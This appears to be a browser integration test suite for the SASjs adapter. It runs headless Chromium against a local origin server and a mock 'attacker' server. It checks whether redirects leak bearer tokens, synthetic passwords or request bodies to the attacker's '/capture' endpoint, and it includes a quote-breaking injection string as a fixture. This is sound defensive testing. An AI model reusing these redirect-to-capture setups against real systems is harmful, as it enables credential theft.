const http = require('http')
const { spawn } = require('child_process')
const fs = require('fs')
const os = require('os')
const path = require('path')

const folderId = 'cc4760b1-e3de-40d4-916c-950cb4e40128'
const fileId = '11111111-2222-3333-4444-555555555555'
const parentId = '22222222-2222-4222-8222-222222222222'
const binId = '33333333-3333-4333-8333-333333333333'
const bundleDir =
  process.env.SASJS_BROWSER_BUNDLE_DIR ||
  path.join(__dirname, '../../build/dist')
const bundle = path.join(bundleDir, 'sasjs-adapter.js')

// Run after `npm run build` with SASJS_BROWSER_DEPLOY_TEST=1. This opt-in
// integration test needs Chromium and the freshly built browser bundle.
const browserSuite =
  process.env.SASJS_BROWSER_DEPLOY_TEST === '1' ? describe : describe.skip
browserSuite('browser Viya deployment over real HTTP', () => {
  let origin, attacker, browser, socket, sid, directory, windowId
  let servers = [],
    requests = [],
    redirect,
    challenge,
    dropUpload,
    moved,
    rootEtag,
    authScenario
  let nextId = 0,
    pending = new Map()
  const send = (method, params = {}, sessionId) =>
    new Promise((resolve, reject) => {
      const id = ++nextId
      pending.set(id, (message) =>
        message.error
          ? reject(new Error(message.error.message))
          : resolve(message.result)
      )
      socket.send(JSON.stringify({ id, method, params, sessionId }))
    })
  const start = (handler) =>
    new Promise((resolve) => {
      const server = http.createServer(handler)
      servers.push(server)
      server.listen(0, '127.0.0.1', () =>
        resolve(`http://127.0.0.1:${server.address().port}`)
      )
    })
  beforeAll(async () => {
    attacker = await start((req, res) => {
      const chunks = []
      req.on('data', (chunk) => chunks.push(chunk))
      req.on('end', () => {
        requests.push({
          host: 'attacker',
          url: req.url,
          method: req.method,
          body: Buffer.concat(chunks).toString()
        })
        res.setHeader('Access-Control-Allow-Origin', origin)
        res.setHeader('Access-Control-Allow-Credentials', 'true')
        res.setHeader(
          'Access-Control-Allow-Headers',
          req.headers['access-control-request-headers'] || '*'
        )
        res.setHeader('Access-Control-Allow-Methods', 'POST, GET, OPTIONS')
        res.end('{}')
      })
    })
    origin = await start((req, res) => {
      const chunks = []
      req.on('data', (chunk) => chunks.push(chunk))
      req.on('end', () => {
        const body = Buffer.concat(chunks).toString()
        requests.push({
          host: 'origin',
          method: req.method,
          url: req.url,
          auth: req.headers.authorization,
          csrf: req.headers['x-csrf'],
          cookie: req.headers.cookie,
          ifMatch: req.headers['if-match'],
          body
        })
        if (req.url === '/') {
          res.setHeader('Set-Cookie', 'session=cookie-secret; Path=/')
          res.setHeader('Content-Type', 'text/html')
          return res.end('<script src="/bundle.js"></script>')
        }
        if (authScenario === 'login' || authScenario === 'login-foreign') {
          if (req.url === '/identities/users/@currentUser') {
            if (moved) {
              res.setHeader('Content-Type', 'application/json')
              return res.end('{"id":"user","name":"User"}')
            }
            res.writeHead(401)
            return res.end('unauthorized')
          }
          if (req.url.startsWith('/SASLogon/logout.do')) return res.end('ok')
          if (req.url === '/SASLogon/login' && req.method === 'GET')
            return res.end(
              '<form action="/SASLogon/login"><input type="hidden" name="key" value="value"></form>'
            )
          if (req.url === '/SASLogon/login' && req.method === 'POST') {
            moved = true
            res.writeHead(authScenario === 'login' ? 302 : 307, {
              Location:
                authScenario === 'login' ? '/logged-in' : `${attacker}/capture`
            })
            return res.end()
          }
          if (req.url === '/logged-in') return res.end('logged in')
        }
        if (authScenario && req.url === '/identities/users/@currentUser') {
          res.writeHead(401)
          return res.end('unauthorized')
        }
        if (authScenario && req.url.startsWith('/SASLogon/logout.do')) {
          res.writeHead(302, {
            Location:
              authScenario === 'foreign' ? `${attacker}/capture` : '/logged-out'
          })
          return res.end()
        }
        if (authScenario && req.url === '/logged-out')
          return res.end('logged out')
        if (challenge && req.url === '/ordinary-csrf') {
          challenge = false
          res.writeHead(403, {
            'x-csrf-header': 'x-csrf',
            'x-csrf': 'legacy-csrf'
          })
          return res.end()
        }
        if (req.url === '/ordinary-state') {
          if (req.headers['if-none-match'] !== '"pending"') {
            res.statusCode = 400
            return res.end('missing etag')
          }
          res.writeHead(304, { ETag: '"pending"', 'Cache-Control': 'no-store' })
          return res.end()
        }
        if (req.url === '/minified-bundle.js') {
          res.setHeader('Content-Type', 'application/javascript')
          return res.end(
            fs.readFileSync(path.join(bundleDir, 'minified_sas9.js'))
          )
        }
        if (req.url === '/bundle.js') {
          res.setHeader('Content-Type', 'application/javascript')
          return res.end(fs.readFileSync(bundle))
        }
        if (
          dropUpload &&
          req.method === 'POST' &&
          req.url.startsWith('/files/files')
        ) {
          dropUpload = false
          res.writeHead(201, {
            'Content-Type': 'application/json',
            'Content-Length': '100'
          })
          res.write('{')
          return setTimeout(() => res.destroy(), 20)
        }
        if (
          challenge &&
          req.method === 'POST' &&
          req.url.startsWith('/files/files')
        ) {
          challenge = false
          res.writeHead(403, {
            'x-csrf-header': 'x-csrf',
            'x-csrf': 'new-csrf'
          })
          return res.end()
        }
        if (
          redirect &&
          req.method === redirect.method &&
          req.url.startsWith(redirect.path)
        ) {
          res.writeHead(redirect.status || 307, { Location: redirect.target })
          return res.end()
        }
        res.setHeader('Content-Type', 'application/json')
        if (req.url.startsWith('/types/types'))
          return res.end(JSON.stringify({ items: [] }))
        if (req.url.startsWith('/folders/folders/@item')) {
          const p = new URL(req.url, origin).searchParams.get('path')
          if (p === '/Public')
            return res.end(
              JSON.stringify({ id: parentId, name: 'Public', type: 'folder' })
            )
          if (moved) {
            res.statusCode = 404
            return res.end('{}')
          }
          res.setHeader('ETag', rootEtag)
          return res.end(
            JSON.stringify({
              id: folderId,
              name: 'app',
              type: 'folder',
              parentFolderUri: `/folders/folders/${parentId}`
            })
          )
        }
        if (req.url === '/folders/folders/@myRecycleBin')
          return res.end(JSON.stringify({ id: binId, type: 'trashFolder' }))
        if (req.url.includes('/members?'))
          return res.end(
            JSON.stringify({
              count: moved ? 1 : 0,
              items: moved
                ? [
                    {
                      name: folderId,
                      uri: `/folders/folders/${folderId}`
                    }
                  ]
                : []
            })
          )
        if (
          req.method === 'PUT' &&
          req.url === `/folders/folders/${folderId}`
        ) {
          moved = true
          const update = JSON.parse(body)
          return res.end(JSON.stringify({ id: folderId, ...update }))
        }
        if (req.method === 'POST' && req.url.startsWith('/folders/folders?')) {
          res.statusCode = 201
          return res.end(
            JSON.stringify({
              id: folderId,
              name: JSON.parse(body).name,
              type: 'folder',
              parentFolderUri: `/folders/folders/${parentId}`
            })
          )
        }
        if (req.method === 'POST' && req.url.startsWith('/files/files')) {
          res.statusCode = 201
          return res.end(JSON.stringify({ id: fileId, links: [] }))
        }
        res.end(JSON.stringify({ id: folderId }))
      })
    })
    directory = fs.mkdtempSync(path.join(os.tmpdir(), 'adapter-chrome-'))
    browser = spawn(
      process.env.CHROME_PATH || '/usr/bin/chromium',
      [
        '--headless=new',
        '--no-sandbox',
        '--disable-gpu',
        '--disable-dev-shm-usage',
        '--remote-debugging-port=0',
        `--user-data-dir=${directory}`,
        'about:blank'
      ],
      { stdio: 'ignore' }
    )
    let info
    for (let i = 0; i < 100; i++) {
      try {
        info = fs
          .readFileSync(path.join(directory, 'DevToolsActivePort'), 'utf8')
          .trim()
          .split('\n')
        break
      } catch {
        await new Promise((r) => setTimeout(r, 100))
      }
    }
    if (!info) throw new Error('Chromium did not start')
    socket = new WebSocket(`ws://127.0.0.1:${info[0]}${info[1]}`)
    await new Promise((resolve, reject) => {
      socket.onopen = resolve
      socket.onerror = reject
    })
    socket.onmessage = ({ data }) => {
      const msg = JSON.parse(data)
      if (pending.has(msg.id)) {
        pending.get(msg.id)(msg)
        pending.delete(msg.id)
      }
    }
    const target = await send('Target.createTarget', { url: 'about:blank' })
    sid = (
      await send('Target.attachToTarget', {
        targetId: target.targetId,
        flatten: true
      })
    ).sessionId
    await send('Page.enable', {}, sid)
    await send('Runtime.enable', {}, sid)
    await send('Page.navigate', { url: origin }, sid)
    for (let i = 0; i < 100; i++) {
      const r = await send(
        'Runtime.evaluate',
        { expression: 'typeof SASjs !== "undefined"', returnByValue: true },
        sid
      )
      if (r.result.value) break
      await new Promise((r) => setTimeout(r, 100))
    }
    const window = await send(
      'Runtime.evaluate',
      { expression: 'globalThis' },
      sid
    )
    windowId = window.result.objectId
  })
  beforeEach(() => {
    requests = []
    redirect = undefined
    authScenario = undefined
    challenge = false
    dropUpload = false
    moved = false
    rootEtag = '"v1"'
  })
  afterAll(async () => {
    if (socket) socket.close()
    if (browser) {
      browser.kill()
      await new Promise((r) => browser.once('exit', r))
    }
    await Promise.all(
      servers.map((server) => new Promise((r) => server.close(r)))
    )
    if (directory) fs.rmSync(directory, { recursive: true, force: true })
  })
  const deploy = async () => {
    const expression = `(async () => { try { const sas = new SASjs.default({ serverUrl: location.origin, serverType: 'SASVIYA', appLoc: '/Public/app' }); await sas.deployServicePack({ members: [{ type: 'file', name: 'asset.txt', code: new TextEncoder().encode('hello') }] }, undefined, undefined, 'bearer-secret', true); return { ok: true } } catch (error) { return { ok: false, message: String(error.message) } } })()`
    const result = await send(
      'Runtime.evaluate',
      { expression, awaitPromise: true, returnByValue: true },
      sid
    )
    if (result.exceptionDetails) throw new Error(result.exceptionDetails.text)
    return result.result.value
  }
  // CDP carries fixture values as arguments, never as JavaScript source.
  const callBrowser = async (functionDeclaration, ...values) => {
    const result = await send(
      'Runtime.callFunctionOn',
      {
        objectId: windowId,
        functionDeclaration,
        arguments: values.map((value) => ({ value })),
        awaitPromise: true,
        returnByValue: true
      },
      sid
    )
    if (result.exceptionDetails) throw new Error(result.exceptionDetails.text)
    return result.result.value
  }
  it('passes browser fixture values as data, including quotes and newlines', async () => {
    const value = `'); throw new Error('injected'); //\n"\\`
    expect(await callBrowser('function (value) { return value }', value)).toBe(
      value
    )
  })
  it.each(['SASVIYA', 'SASJS', 'SAS9'])(
    'rejects browser client_credentials before any request for %s',
    async (serverType) => {
      const result = await callBrowser(
        `async function (serverType) { const sas = new SASjs.default({serverUrl: location.origin, serverType}); try { await sas.request('test', null, {}, undefined, {grantType:'client_credentials', client:'id', secret:'secret', access_token:'supplied'}); return {ok:true} } catch (e) { return {ok:false, message:String(e.message)} } }`,
        serverType
      )
      expect(result).toMatchObject({ ok: false })
      expect(result.message).toMatch(/client_credentials.*Node/i)
      expect(requests.filter((r) => r.url !== '/favicon.ico')).toEqual([])
    }
  )
  it.each(['SASVIYA', 'SASJS', 'SAS9'])(
    'follows an ordinary same-origin redirect for %s',
    async (serverType) => {
      redirect = {
        method: 'GET',
        path: '/ordinary-redirect',
        target: '/ordinary-final',
        status: 302
      }
      const result = await callBrowser(
        `async function (serverType) { const sas = new SASjs.default({serverUrl: location.origin, serverType}); const client = sas.requestClient; try { const result = await client.get('/ordinary-redirect', 'legacy-bearer'); return {ok:true,status:result.status} } catch (e) { return {ok:false,error:String(e.message)} } }`,
        serverType
      )
      expect(result).toEqual({ ok: true, status: 200 })
      expect(
        requests.some(
          (r) =>
            r.url === '/ordinary-final' && r.auth === 'Bearer legacy-bearer'
        )
      ).toBe(true)
    }
  )
  it('rejects unsupported explicit grants in the minified SAS9 bundle', async () => {
    const expression = `(async () => { const old = globalThis.SASjs; try { await new Promise((resolve,reject) => { const script = document.createElement('script'); script.src='/minified-bundle.js'; script.onload=resolve; script.onerror=reject; document.head.appendChild(script) }); const sas = new SASjs.default({serverUrl:location.origin}); const errors=[]; for (const grantType of ['client_credentials','password']) { try { await sas.request('test',null,{},undefined,{grantType,access_token:'supplied'}); errors.push('accepted') } catch(e) { errors.push(String(e.message)) } } return errors } finally { globalThis.SASjs=old } })()`
    const result = await send(
      'Runtime.evaluate',
      { expression, awaitPromise: true, returnByValue: true },
      sid
    )
    expect(result.result.value[0]).toMatch(/client_credentials.*Node/i)
    expect(result.result.value[1]).toMatch(/Unsupported OAuth grant/i)
    expect(
      requests.filter(
        (r) => !['/favicon.ico', '/minified-bundle.js'].includes(r.url)
      )
    ).toEqual([])
  })
  it('rejects browser client_credentials in the exported SASjsApiClient before dispatch', async () => {
    const expression = `(async () => { const client = new SASjs.SASjsApiClient(new SASjs.SasjsRequestClient(location.origin)); try { await client.executeJob({_program:'test'},'/Public',{grantType:'client_credentials',client:'id',secret:'secret',access_token:'supplied'}); return {ok:true} } catch(e) { return {ok:false,error:String(e.message)} } })()`
    const result = await send(
      'Runtime.evaluate',
      { expression, awaitPromise: true, returnByValue: true },
      sid
    )
    expect(result.result.value.ok).toBe(false)
    expect(result.result.value.error).toMatch(/client_credentials.*Node/i)
    expect(requests.filter((r) => r.url !== '/favicon.ico')).toEqual([])
  })
  it('allows the legacy browser request serverUrl override', async () => {
    await callBrowser(
      `async function (attacker) { const sas = new SASjs.default({serverUrl:location.origin,serverType:'SASJS'}); try { await sas.request('test',null,{serverUrl:attacker},undefined,{access_token:'legacy'}); return {ok:true} } catch(e) { return {ok:false,error:String(e.message)} } }`,
      attacker
    )
    expect(
      requests.some((r) => r.host === 'attacker' && r.method === 'POST')
    ).toBe(true)
  })
  it('retains a browser bearer CSRF challenge on the next request', async () => {
    challenge = true
    const expression = `(async () => { const sas = new SASjs.default({serverUrl:location.origin, serverType:'SASVIYA'}); await sas.requestClient.get('/ordinary-csrf','legacy-bearer'); await sas.requestClient.get('/ordinary-after','legacy-bearer'); return sas.getCsrfToken() })()`
    const result = await send(
      'Runtime.evaluate',
      { expression, awaitPromise: true, returnByValue: true },
      sid
    )
    expect(result.result.value).toEqual({
      headerName: 'x-csrf',
      value: 'legacy-csrf'
    })
    expect(requests.find((r) => r.url === '/ordinary-after').csrf).toBe(
      'legacy-csrf'
    )
  })
  it('checks a logged-out session across same-origin logout redirects', async () => {
    authScenario = 'same'
    const expression = `(async () => { try { const sas = new SASjs.default({serverUrl: location.origin, serverType: 'SASVIYA'}); const result = await sas.checkSession(); return { ok: true, loggedIn: result.isLoggedIn } } catch (e) { return {ok: false, message: String(e)} } })()`
    const result = await send(
      'Runtime.evaluate',
      { expression, awaitPromise: true, returnByValue: true },
      sid
    )
    expect(result.result.value).toEqual({ ok: true, loggedIn: false })
    expect(requests.some((r) => r.url === '/logged-out')).toBe(true)
  })
  // Ordinary browser transport intentionally retains upstream redirect behavior.
  it('follows a foreign logout redirect (legacy browser behavior)', async () => {
    authScenario = 'foreign'
    const expression = `(async () => { try { const sas = new SASjs.default({serverUrl: location.origin, serverType: 'SASVIYA'}); await sas.checkSession(); return {ok:true} } catch (e) { return {ok:false} } })()`
    const result = await send(
      'Runtime.evaluate',
      { expression, awaitPromise: true, returnByValue: true },
      sid
    )
    expect(result.result.value).toEqual({ ok: true })
    expect(requests.some((r) => r.url.startsWith('/SASLogon/logout.do'))).toBe(
      true
    )
    expect(requests.some((r) => r.host === 'attacker')).toBe(true)
  })
  it('cannot distinguish same-origin and foreign logout redirects with browser manual fetch', async () => {
    const outcomes = []
    for (const scenario of ['same', 'foreign']) {
      authScenario = scenario
      const result = await send(
        'Runtime.evaluate',
        {
          expression: `(async () => { const r = await fetch('/SASLogon/logout.do?', {redirect:'manual', credentials:'include'}); return {type:r.type, status:r.status, location:r.headers.get('location'), url:r.url} })()`,
          awaitPromise: true,
          returnByValue: true
        },
        sid
      )
      outcomes.push(result.result.value)
    }
    expect(outcomes).toEqual([
      {
        type: 'opaqueredirect',
        status: 0,
        location: null,
        url: `${origin}/SASLogon/logout.do?`
      },
      {
        type: 'opaqueredirect',
        status: 0,
        location: null,
        url: `${origin}/SASLogon/logout.do?`
      }
    ])
    expect(requests.filter((r) => r.host === 'attacker')).toEqual([])
    expect(requests.some((r) => r.url === '/logged-out')).toBe(false)
  })
  it('does not forward a password-bearing 307 when browser fetch is manual', async () => {
    redirect = {
      method: 'POST',
      path: '/ordinary-job',
      target: `${attacker}/capture`
    }
    const result = await send(
      'Runtime.evaluate',
      {
        expression: `(async () => { const r = await fetch('/ordinary-job', {method:'POST', body:'password=synthetic-secret', redirect:'manual', credentials:'include'}); return {type:r.type, status:r.status, location:r.headers.get('location')} })()`,
        awaitPromise: true,
        returnByValue: true
      },
      sid
    )
    expect(result.result.value).toEqual({
      type: 'opaqueredirect',
      status: 0,
      location: null
    })
    expect(requests.filter((r) => r.host === 'attacker')).toEqual([])
    expect(requests.filter((r) => r.url === '/ordinary-job')).toHaveLength(1)
  })
  it('logs in after a same-origin redirect without replaying the password', async () => {
    authScenario = 'login'
    const expression = `(async () => { try { const sas = new SASjs.default({serverUrl: location.origin, serverType: 'SASVIYA'}); const result = await sas.logIn('synthetic-user', 'synthetic-password'); return {ok:true, loggedIn:result.isLoggedIn} } catch(e) { return {ok:false, error:String(e)} } })()`
    const result = await send(
      'Runtime.evaluate',
      { expression, awaitPromise: true, returnByValue: true },
      sid
    )
    expect(result.result.value).toEqual({ ok: true, loggedIn: true })
    expect(
      requests.filter((r) => r.method === 'POST' && r.url === '/SASLogon/login')
    ).toHaveLength(1)
    expect(
      requests.some((r) => r.url === '/logged-in' && r.method === 'GET')
    ).toBe(true)
    expect(requests.filter((r) => r.host === 'attacker')).toEqual([])
  })
  it('documents that a legacy cross-origin 307 forwards the synthetic login body', async () => {
    authScenario = 'login-foreign'
    const expression = `(async () => { try { const sas = new SASjs.default({serverUrl: location.origin, serverType: 'SASVIYA'}); await sas.logIn('synthetic-user', 'synthetic-password'); return {ok:true} } catch(e) { return {ok:false} } })()`
    const result = await send(
      'Runtime.evaluate',
      { expression, awaitPromise: true, returnByValue: true },
      sid
    )
    expect(result.result.value).toEqual({ ok: true })
    expect(
      requests.filter((r) => r.method === 'POST' && r.url === '/SASLogon/login')
    ).toHaveLength(1)
    expect(
      requests.some(
        (r) =>
          r.host === 'attacker' &&
          r.method === 'POST' &&
          r.body.includes('synthetic-password')
      )
    ).toBe(true)
  })
  it('allows ordinary bearer requests and preserves the session cookie', async () => {
    await send(
      'Runtime.evaluate',
      {
        expression: "document.cookie = 'session=cookie-secret; Path=/'",
        returnByValue: true
      },
      sid
    )
    const expression = `(async () => { const sas = new SASjs.default({ serverUrl: location.origin, serverType: 'SASVIYA', appLoc: '/Public/app' }); const folder = await sas.getFolder('/Public', 'bearer-secret'); return folder.id })()`
    const result = await send(
      'Runtime.evaluate',
      { expression, awaitPromise: true, returnByValue: true },
      sid
    )
    expect(result.result.value).toBe(parentId)
    expect(
      requests.some(
        (r) =>
          r.auth === 'Bearer bearer-secret' &&
          r.cookie === 'session=cookie-secret'
      )
    ).toBe(true)
  })
  it('follows a legacy browser bearer redirect without clearing stored tokens', async () => {
    redirect = {
      method: 'GET',
      path: '/folders/folders/@item',
      target: `${attacker}/capture`
    }
    const expression = `(async () => { localStorage.setItem('accessToken','preserve-me'); const sas = new SASjs.default({ serverUrl: location.origin, serverType: 'SASVIYA', appLoc: '/Public/app' }); try { await sas.getFolder('/Public', 'bearer-secret') } catch {} return localStorage.getItem('accessToken') })()`
    const result = await send(
      'Runtime.evaluate',
      { expression, awaitPromise: true, returnByValue: true },
      sid
    )
    expect(result.result.value).toBe('preserve-me')
    expect(requests.some((r) => r.host === 'attacker')).toBe(true)
  })
  it('follows redirects for ordinary authenticated requests in a real browser', async () => {
    redirect = {
      method: 'GET',
      path: '/folders/folders/@item',
      target: `${attacker}/capture`
    }
    const expression = `(async () => { const sas = new SASjs.default({ serverUrl: location.origin, serverType: 'SASVIYA', appLoc: '/Public/app' }); try { const value = await sas.getFolder('/Public', 'bearer-secret'); return {ok:true,value} } catch (e) { return {ok:false,error:String(e.message)} } })()`
    const result = await send(
      'Runtime.evaluate',
      { expression, awaitPromise: true, returnByValue: true },
      sid
    )
    expect(
      requests.some(
        (r) =>
          r.url.startsWith('/folders/folders/@item') &&
          r.auth === 'Bearer bearer-secret'
      )
    ).toBe(true)
    expect(requests.some((r) => r.host === 'attacker')).toBe(true)
    expect(result.result.value.ok).toBe(true)
  })
  it.each([false, true])(
    'legacy cookie/no-bearer browser 307 forwards the synthetic body (cookie=%s)',
    async (withCookie) => {
      redirect = {
        method: 'POST',
        path: '/ordinary-job',
        target: `${attacker}/capture`
      }
      const result = await callBrowser(
        `async function (withCookie) { localStorage.removeItem('accessToken'); localStorage.setItem('refreshToken','preserve-me'); document.cookie = 'session=; Max-Age=0; Path=/'; if (withCookie) document.cookie = 'session=cookie-secret; Path=/'; const client = new SASjs.SasjsRequestClient(location.origin); try { await client.post('/ordinary-job', 'confidential-body-secret', undefined, 'text/plain'); return {ok:true} } catch (e) { return {ok:false, token:localStorage.getItem('refreshToken')} } }`,
        withCookie
      )
      expect(result).toEqual({ ok: true })
      const posts = requests.filter((r) => r.url === '/ordinary-job')
      expect(posts).toHaveLength(1)
      expect(posts[0].body).toContain('body-secret')
      expect(posts[0].cookie || '').toBe(
        withCookie ? 'session=cookie-secret' : ''
      )
      expect(
        requests.some(
          (r) =>
            r.host === 'attacker' &&
            r.method === 'POST' &&
            r.body === 'confidential-body-secret'
        )
      ).toBe(true)
      expect(requests.filter((r) => r.url === '/')).toEqual([])
      await send(
        'Runtime.evaluate',
        { expression: "document.cookie = 'session=cookie-secret; Path=/'" },
        sid
      )
    }
  )
  it.each([false, true])(
    'legacy explicit cross-origin request sends the synthetic body (custom header=%s)',
    async (customHeader) => {
      const result = await callBrowser(
        `async function (attacker, customHeader) { localStorage.removeItem('accessToken'); const client = new SASjs.SasjsRequestClient(location.origin); try { await client.post(attacker + '/capture', 'confidential-browser-body', undefined, 'text/plain', customHeader ? {'X-CSRF-Token':'csrf-secret'} : {}); return {ok:true} } catch (e) { return {ok:false} } }`,
        attacker,
        customHeader
      )
      expect(result).toEqual({ ok: true })
      expect(
        requests.some(
          (r) => r.host === 'attacker' && r.body === 'confidential-browser-body'
        )
      ).toBe(true)
    }
  )
  it('preserves a real conditional 304 in the browser', async () => {
    const expression = `(async () => { const client = new SASjs.SasjsRequestClient(location.origin); try { const res = await client.get('/ordinary-state', 'bearer-secret', 'text/plain', {'If-None-Match':'"pending"'}); return {ok:true,status:res.status} } catch (e) { return {ok:false,error:String(e.message)} } })()`
    const result = await send(
      'Runtime.evaluate',
      { expression, awaitPromise: true, returnByValue: true },
      sid
    )
    expect(result.result.value).toEqual({ ok: true, status: 304 })
    expect(requests.filter((r) => r.url === '/ordinary-state')).toHaveLength(1)
  })
  it('sends the exact weak folder ETag in the browser', async () => {
    rootEtag = 'W/"v1"'
    expect(await deploy()).toEqual({ ok: true })
    const moves = requests.filter(
      (r) => r.method === 'PUT' && r.url === `/folders/folders/${folderId}`
    )
    expect(moves).toHaveLength(1)
    expect(moves[0].ifMatch).toBe('W/"v1"')
  })
  it('uploads a file in a browser with bearer, session cookie and CSRF retry', async () => {
    challenge = true
    expect(await deploy()).toEqual({ ok: true })
    const uploads = requests.filter(
      (r) => r.method === 'POST' && r.url.startsWith('/files/files')
    )
    expect(uploads).toHaveLength(2)
    expect(uploads[1]).toMatchObject({
      auth: 'Bearer bearer-secret',
      csrf: 'new-csrf',
      cookie: 'session=cookie-secret'
    })
    expect(uploads[1].body).toContain('hello')
  })
  it('rejects redirect on file upload without forwarding credentials', async () => {
    redirect = {
      method: 'POST',
      path: '/files/files',
      target: `${attacker}/capture`
    }
    expect((await deploy()).ok).toBe(false)
    expect(requests.filter((r) => r.host === 'attacker')).toEqual([])
    expect(
      requests.filter(
        (r) => r.method === 'POST' && r.url.startsWith('/files/files')
      )
    ).toHaveLength(1)
    expect(requests.filter((r) => r.method === 'GET' && r.url === '/')).toEqual(
      []
    )
  })
  it('does not replay an upload after the server drops its response', async () => {
    dropUpload = true
    expect((await deploy()).ok).toBe(false)
    expect(
      requests.filter(
        (r) => r.method === 'POST' && r.url.startsWith('/files/files')
      )
    ).toHaveLength(1)
    expect(requests.filter((r) => r.method === 'GET' && r.url === '/')).toEqual(
      []
    )
  })
  it('blocks cross-origin redirect before sending credentials', async () => {
    redirect = {
      method: 'GET',
      path: '/folders/folders/@item',
      target: `${attacker}/capture`
    }
    expect((await deploy()).ok).toBe(false)
    expect(requests.filter((r) => r.host === 'attacker')).toEqual([])
  })
})
